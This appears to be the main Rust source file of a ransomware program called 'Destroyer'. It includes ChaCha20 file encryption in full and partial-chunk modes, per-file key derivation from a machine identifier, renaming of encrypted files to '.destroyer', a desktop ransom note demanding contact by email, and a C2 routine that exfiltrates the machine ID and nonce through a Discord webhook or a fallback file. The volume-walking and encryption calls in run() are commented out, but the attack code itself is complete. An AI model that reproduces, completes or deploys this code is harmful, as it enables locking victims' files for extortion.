// #![windows_subsystem = "windows"]
mod c2;
mod gui;
mod Helper;

use crate::c2::Channel;
use crate::c2::c2_manager::ExfilPayload;
use crate::c2::discord::DiscordChannel;
use crate::c2::fallback::{self, Fallback};
use crate::gui::radio;
use crate::gui::window::GUI_window;

use chacha20::{
    cipher::{KeyIvInit, StreamCipher, StreamCipherSeek},
    ChaCha20,
};
use eframe::egui::Color32;
use rand::RngExt;
use sha2::{Digest, Sha256};
use std::io::{Read, Seek, SeekFrom, Write};
use std::path::{Path, PathBuf};

// the generated rust file in the build where the public obfuscated public key exist
include!(concat!(env!("OUT_DIR"), "/rsa_pub.rs"));

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum EncryptionMode {
    Full,               // Encrypt the entire file.
    PartialSmallChunks, // Partial encryption using small chunks.
    PartialLargeChunks, // Partial encryption using large chunks.
}

impl EncryptionMode {
    fn get(size_bytes: u64) -> Self {
        let mb = size_bytes / (1024 * 1024);
        match mb {
            0..=2 => Self::Full,
            3..=10 => Self::PartialSmallChunks,
            _ => Self::PartialLargeChunks,
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
struct Counter {
    data_size: u64,
    files_locked: u64,
}

impl Counter {
    fn new() -> Counter {
        Counter {
            data_size: 0,
            files_locked: 0,
        }
    }

    fn increment(&mut self, size: u64) {
        self.data_size += size;
        self.files_locked += 1;
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
struct Destroyer {
    public_key: &'static str,
    white_list_extensions: Vec<String>, // extension that the program will skip in encryption
    gen_file_extension: String, // the generated file extension after encrypting example : (encrypted_file.extension)
    exfil_payload: ExfilPayload,
    counter: Counter,
    // delay: Duration, // delay between file encryption
}

impl Destroyer {
    fn new(public_key: &'static str, gen_file_extension: String) -> Destroyer {
        let mut nonce = [0u8; 12];
        rand::rng().fill(&mut nonce);
        let nonce_hex = hex::encode(nonce);

        Destroyer {
            public_key,
            white_list_extensions: Helper::global_var::white_list(),
            gen_file_extension,
            exfil_payload: ExfilPayload {
                machine_identifier: Helper::rand::random_hex(32),
                machine_hardware_id: device_fingerprint::generate(),
                nonce_hex,
            },
            counter: Counter::new(),
            // delay: Duration::from_millis(200),
        }
    }

    fn already_effected() -> bool {
        match Helper::files_io::fallback_file() {
            Some(path) => path.exists(),
            None => false,
        }
    }

    fn derive_file_key(&self, file: &Path, nonce: &[u8; 12]) -> [u8; 32] {
        let canonical = file
            .to_string_lossy()
            .trim_end_matches(".destroyer") // "test.audit.destroyer" → "test.audit" ✅
            .to_lowercase();

        let mut hasher = Sha256::new();
        hasher.update(self.exfil_payload.machine_identifier.as_bytes());
        hasher.update(nonce);
        hasher.update(canonical.as_bytes());
        let out = hasher.finalize();
        let mut key = [0u8; 32];
        key.copy_from_slice(&out);
        key
    }

    fn nonce_bytes(&self) -> [u8; 12] {
        let mut buf = [0u8; 12];
        // hex::decode returns Vec<u8>; copy up to 12 bytes.
        if let Ok(v) = hex::decode(&self.exfil_payload.nonce_hex) {
            let n = v.len().min(12);
            buf[..n].copy_from_slice(&v[..n]);
        }
        buf
    }

    fn run(&mut self) {
        // if Destroyer::already_effected() {
        //     std::process::exit(0);
        // }

        // Write the fallback FIRST, so if the process crashes mid-encryption
        // the machine_id + nonce are still recoverable.
        // {
        //     let fb = Fallback::new(
        //         Helper::files_io::fallback_file().unwrap_or_default(),
        //         self.public_key,
        //     );
        //     if let Err(_) = fb.send(&self.exfil_payload) {
        //         return;
        //     }
        // }

        // let nonce = self.nonce_bytes();

        // // Discover targets.
        // let roots = Helper::finder::collect_roots();
        // let mut targets: Vec<PathBuf> = Vec::new();
        // for root in &roots {
        //     targets.extend(Helper::finder::walk_volume(
        //         root,
        //         self.white_list_extensions.clone(),
        //     ));
        // }

        // // Encrypt each discovered file.
        // for file in targets {
        //     // self.encrypt(file, &nonce);
        // }

        // if self.counter.files_locked >= 1 {
        //     self.ransomeware_message_writer();
        //     // self.send_to_c2();
        // }

        GUI_window::new(
            self.exfil_payload.machine_hardware_id.clone(),
            Color32::from_rgb(255, 214, 34),
        ).with_stats(self.counter.files_locked, self.counter.data_size).build_gui();

    }

    fn encrypt(&mut self, file: PathBuf, nonce: &[u8; 12]) {
        let file_size = Helper::files_io::file_size(&file);

        let mut encryption_mode = EncryptionMode::get(file_size);
        let ext = Helper::files_io::get_file_extension(&file);
        if Helper::global_var::encrypt_all().iter().any(|b| b == &ext) {
            encryption_mode = EncryptionMode::Full;
        }

        let key = self.derive_file_key(&file, nonce);
        if let Err(_e) = Self::apply_encryption(&file, &key, nonce, file_size, &encryption_mode) {
            return;
        }

        let mut new_path = file.clone();
        let new_name = format!(
            "{}.{}",
            file.file_name().unwrap().to_string_lossy(),
            self.gen_file_extension.trim_start_matches('.'),
        );
        new_path.set_file_name(new_name);

        if new_path.exists() {
            let _ = std::fs::remove_file(&new_path);
        }
        let _ = std::fs::rename(&file, &new_path);
        self.counter.increment(file_size);
    }

fn apply_encryption(
    file: &Path,
    key: &[u8; 32],
    nonce: &[u8; 12],
    file_size: u64,
    mode: &EncryptionMode,
) -> Result<(), std::io::Error> {
    use std::fs::OpenOptions;
    let mut f = OpenOptions::new().read(true).write(true).open(file)?;

    let chunks: Vec<(u64, usize)> = match mode {
        EncryptionMode::Full => vec![(0, file_size as usize)],
        EncryptionMode::PartialSmallChunks => {
            let cs = 32 * 1024u64;
            vec![
                (0, cs.min(file_size) as usize),
                (
                    (file_size / 4).min(file_size.saturating_sub(cs)),
                    cs.min(file_size) as usize,
                ),
                (
                    (file_size / 2).min(file_size.saturating_sub(cs)),
                    cs.min(file_size) as usize,
                ),
            ]
        }
        EncryptionMode::PartialLargeChunks => {
            let cs = 64 * 1024u64;
            let mut v = Vec::with_capacity(5);
            for pct in [0u64, 20, 40, 60, 80] {
                let off = (file_size * pct / 100).min(file_size.saturating_sub(cs));
                v.push((off, cs.min(file_size) as usize));
            }
            v
        }
    };

    let mut cipher = ChaCha20::new(key.into(), nonce.into());
    let mut buffer = vec![0u8; 64 * 1024];

    for (offset, len) in chunks {
        if len == 0 || offset >= file_size {
            continue;
        }
        let len = len.min((file_size - offset) as usize);
        if len == 0 {
            continue;
        }

        f.seek(SeekFrom::Start(offset))?;
        f.read_exact(&mut buffer[..len])?;

        cipher.seek(offset);
        cipher.apply_keystream(&mut buffer[..len]);

        f.seek(SeekFrom::Start(offset))?;
        f.write_all(&buffer[..len])?;
    }

    Ok(())
}

    fn ransomeware_message_writer(&self) {
        let desktop = match dirs::desktop_dir() {
            Some(path) => path,
            None => return,
        };
        let email = Helper::global_var::contact_email();
        let name = Helper::global_var::program_name();
        let ransomeware_file = desktop.join(format!("{}.txt", name));

        let message = format!(
            "All of your files have been encrypted.\n\
             To unlock them, contact me at {}.\n\
             Your encryption code is: {}\n\
             total encrypted files: {}\n\
             total data size: {} bytes",
            email,
            self.exfil_payload.machine_hardware_id, // reference for you
            self.counter.files_locked,
            self.counter.data_size
        );
        let _ = std::fs::write(ransomeware_file, message);
    }

    fn send_to_c2(&self) {
        let mut payload = self.exfil_payload.clone();
        let mut c2 = c2::c2_manager::C2::new();

        // let mut discord_url = Helper::global_var::webhook_url();

        // if !discord_url.is_empty() {
        // c2 = c2.with(Box::new(DiscordChannel { url: discord_url.clone() }));
        // }

        if let Some(path) = Helper::files_io::fallback_file() {
            c2 = c2.fallback(Box::new(Fallback {
                path,
                public_key: self.public_key,
            }));
        }

        let _ = c2.send(&payload);

        c2.destroy();
        payload.destroy();
        // discord_url.zeroize();
    }
}

fn main() {
    #[cfg(windows)]
    unsafe {
        std::env::set_var("WGPU_BACKEND", "dx12");
    }
    let mut ransomeware = Destroyer::new(rsa_public_key(), ".destroyer".to_string());
    ransomeware.run();

    std::thread::sleep(std::time::Duration::from_secs(5000));
}
